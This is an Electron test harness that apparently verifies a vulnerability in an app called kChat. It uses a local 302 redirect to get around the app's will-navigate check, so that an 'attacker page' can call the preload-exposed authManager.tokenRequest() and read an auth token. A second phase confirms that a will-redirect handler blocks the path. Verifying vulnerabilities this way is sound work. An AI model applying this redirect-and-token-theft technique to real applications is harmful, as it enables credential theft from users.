
const { app, BrowserWindow, ipcMain } = require('electron');
const path = require('path');
const http = require('http');

const PORT_A = 4101;
const PORT_B = 4102;
const PORT_C = 4103;                       // NEW: pure-302 server
const SECRET = 'SECRET-TOKEN-12345';
const events = [];

function log(...a) { const line = a.map(x => typeof x === 'string' ? x : JSON.stringify(x)).join(' '); events.push(line); console.log('[harness]', line); }

ipcMain.handle('TOKEN_REQUEST', () => ({ token: SECRET }));

const pageA = '<!doctype html><html><head><meta charset="utf-8"><title>SERVER-PAGE-A</title></head><body>' +
  '<h1>server page A - origin http://127.0.0.1:' + PORT_A + '</h1>' +
  '<a id="go" href="http://127.0.0.1:' + PORT_B + '/attacker.html">click</a>' +
  '</body></html>';

const pageB = '<!doctype html><html><head><meta charset="utf-8"><title>ATTACKER-PENDING</title></head><body>' +
  '<h1>attacker page B</h1><pre id="out">pending</pre>' +
  '<script>' +
  'window.__probe = { origin: location.origin, hasAuthManager: typeof window.authManager, keys: (window.authManager ? Object.keys(window.authManager) : []) };' +
  'try {' +
  '  if (window.authManager && window.authManager.tokenRequest) {' +
  '    window.authManager.tokenRequest().then(function(t){' +
  '      window.__probe.token = t;' +
  '      document.title = "ATTACKER-GOT:" + JSON.stringify(t);' +
  '      document.getElementById("out").textContent = JSON.stringify(t);' +
  '    }).catch(function(e){ window.__probe.err = String(e); document.title = "ATTACKER-ERR:" + String(e); });' +
  '  } else {' +
  '    document.title = "ATTACKER-NO-PRELOAD";' +
  '  }' +
  '} catch (e) { window.__probe.err = String(e); document.title = "ATTACKER-THREW:" + String(e); }' +
  '</script></body></html>';

function serve(port, body) {
  return new Promise((resolve) => {
    const srv = http.createServer((req, res) => {
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end(body);
    });
    srv.listen(port, '127.0.0.1', () => resolve(srv));
  });
}

// NEW: every request answers 302 -> attacker origin on PORT_B
function serve302(port, location) {
  return new Promise((resolve) => {
    const srv = http.createServer((req, res) => {
      log('SERVER-4103 hit', req.method, req.url, '-> 302 Location: ' + location);
      res.writeHead(302, { 'Location': location, 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
      res.end('<html><body>redirecting</body></html>');
    });
    srv.listen(port, '127.0.0.1', () => resolve(srv));
  });
}

let navCount = 0;
let redirectCount = 0;
let blockCount = 0;

// kChat rule, copied in spirit from webContentEvents.ts:77-87
function generateWillNavigate(id) {
  return (event, url) => {
    navCount++;
    let parsedURL = null;
    try { parsedURL = new URL(url); } catch (e) { parsedURL = null; }
    if (!parsedURL || (parsedURL.protocol !== 'mailto:' && parsedURL.protocol !== 'http:' && parsedURL.protocol !== 'https:')) {
      log('PREVENTED will-navigate', url);
      event.preventDefault();
    } else {
      log('ALLOWED will-navigate', url, 'protocol=' + parsedURL.protocol);
    }
  };
}

// NEW: pure observer, mirrors "kChat has no will-redirect handler" but counts firings
const onWillRedirect = (event, url, isInPlace, isMainFrame) => {
  redirectCount++;
  log('WILL-REDIRECT #' + redirectCount, 'url=' + url, 'isInPlace=' + isInPlace, 'isMainFrame=' + isMainFrame);
};

const sleep = (ms) => new Promise(r => setTimeout(r, ms));

let win, wc;

async function snap() {
  const s = await wc.executeJavaScript('JSON.stringify({url: location.href, origin: location.origin, title: document.title, hasAuthManager: typeof window.authManager, probe: window.__probe || null})');
  return JSON.parse(s);
}

async function phase(label, trigger) {
  const before = wc.getURL();
  const navPromise = new Promise((resolve) => {
    let done = false;
    const onFinish = () => { if (!done) { done = true; resolve('did-finish-load'); } };
    wc.once('did-finish-load', onFinish);
    wc.once('did-fail-load', (e, code, desc, url, isMain) => { if (isMain && !done) { done = true; resolve('did-fail-load ' + code + ' ' + desc); } });
    setTimeout(() => { if (!done) { done = true; resolve('NO-NAVIGATION (blocked or same-doc) within 8s'); } }, 8000);
  });
  await trigger();
  const outcome = await navPromise;
  await sleep(800);
  const s = await snap();
  log(label, 'before=' + before, 'outcome=' + outcome, 'getTitle=' + JSON.stringify(wc.getTitle()), 'renderer=' + JSON.stringify(s));
  return { label, before, outcome, title: wc.getTitle(), renderer: s };
}

async function run() {
  await app.whenReady();
  await serve(PORT_A, pageA);
  await serve(PORT_B, pageB);
  await serve302(PORT_C, 'http://127.0.0.1:' + PORT_B + '/attacker.html');
  log('servers up: A=127.0.0.1:' + PORT_A + ' B=127.0.0.1:' + PORT_B + ' C(302)=127.0.0.1:' + PORT_C);

  win = new BrowserWindow({
    show: false, width: 900, height: 600,
    webPreferences: {
      preload: path.join(__dirname, 'preload.js'),
      contextIsolation: true,
      nodeIntegration: false,
    },
  });
  wc = win.webContents;
  wc.on('will-navigate', generateWillNavigate(wc.id));
  wc.on('will-redirect', onWillRedirect);              // NEW observer
  wc.on('did-navigate', (e, url) => log('did-navigate', url));
  wc.on('did-redirect-navigation', (e, url) => log('did-redirect-navigation', url));
  wc.on('will-frame-navigate', (d) => log('will-frame-navigate', d.url, 'isMainFrame=' + d.isMainFrame));

  const results = {};
  await win.loadURL('http://127.0.0.1:' + PORT_A + '/index.html');
  await sleep(500);
  results.baseline = await snap();
  log('BASELINE page A', JSON.stringify(results.baseline));

  results.handler_counts = {
    willNavigate: wc.listenerCount('will-navigate'),
    willRedirect: wc.listenerCount('will-redirect'),
    note: 'kChat server view attaches 0, harness attaches 1 observer for measurement',
  };
  log('HANDLER-COUNTS will-navigate=' + wc.listenerCount('will-navigate') + ' will-redirect=' + wc.listenerCount('will-redirect'));

  // -------- PHASE 5 (NEW PATH): 302 on PORT_C -> foreign origin on PORT_B --------
  await win.loadURL('http://127.0.0.1:' + PORT_A + '/index.html');
  await sleep(400);
  const pre5 = { nav: navCount, redir: redirectCount };
  results.phase5_302 = await phase('PHASE5 302-redirect A->C->B', async () => {
    await wc.executeJavaScript('location.href = "http://127.0.0.1:' + PORT_C + '/start"');
  });
  await sleep(600);
  results.phase5_after = await snap();
  results.phase5_counts = {
    willNavigateFired: navCount - pre5.nav,
    willRedirectFired: redirectCount - pre5.redir,
    willRedirectHandlers: wc.listenerCount('will-redirect'),
  };
  log('PHASE5-COUNTS will-navigate+=' + (navCount - pre5.nav) + ' will-redirect+=' + (redirectCount - pre5.redir));

  // -------- PHASE 5b (counterfactual): same path, but a will-redirect handler that cancels --------
  wc.removeListener('will-redirect', onWillRedirect);
  const onBlock = (event, url) => { blockCount++; log('WILL-REDIRECT-BLOCK #' + blockCount, 'url=' + url); event.preventDefault(); };
  wc.on('will-redirect', onBlock);
  await win.loadURL('http://127.0.0.1:' + PORT_A + '/index.html');
  await sleep(400);
  const pre5b = { nav: navCount, redir: redirectCount };
  results.phase5b_preventDefault = await phase('PHASE5b 302 with preventDefault', async () => {
    await wc.executeJavaScript('location.href = "http://127.0.0.1:' + PORT_C + '/start"');
  });
  results.phase5b_counts = { willRedirectFired: redirectCount - pre5b.redir, blocked: blockCount };
  log('PHASE5b-COUNTS will-redirect+=' + (redirectCount - pre5b.redir) + ' blocked=' + blockCount);

  results.events = events;
  require('fs').writeFileSync(path.join(__dirname, 'result_redirect.json'), JSON.stringify(results, null, 2));
  console.log('HARNESS_RESULT ' + JSON.stringify(results));
  app.exit(0);
}

run().catch((e) => { console.log('HARNESS_FATAL ' + (e && e.stack || e)); app.exit(2); });
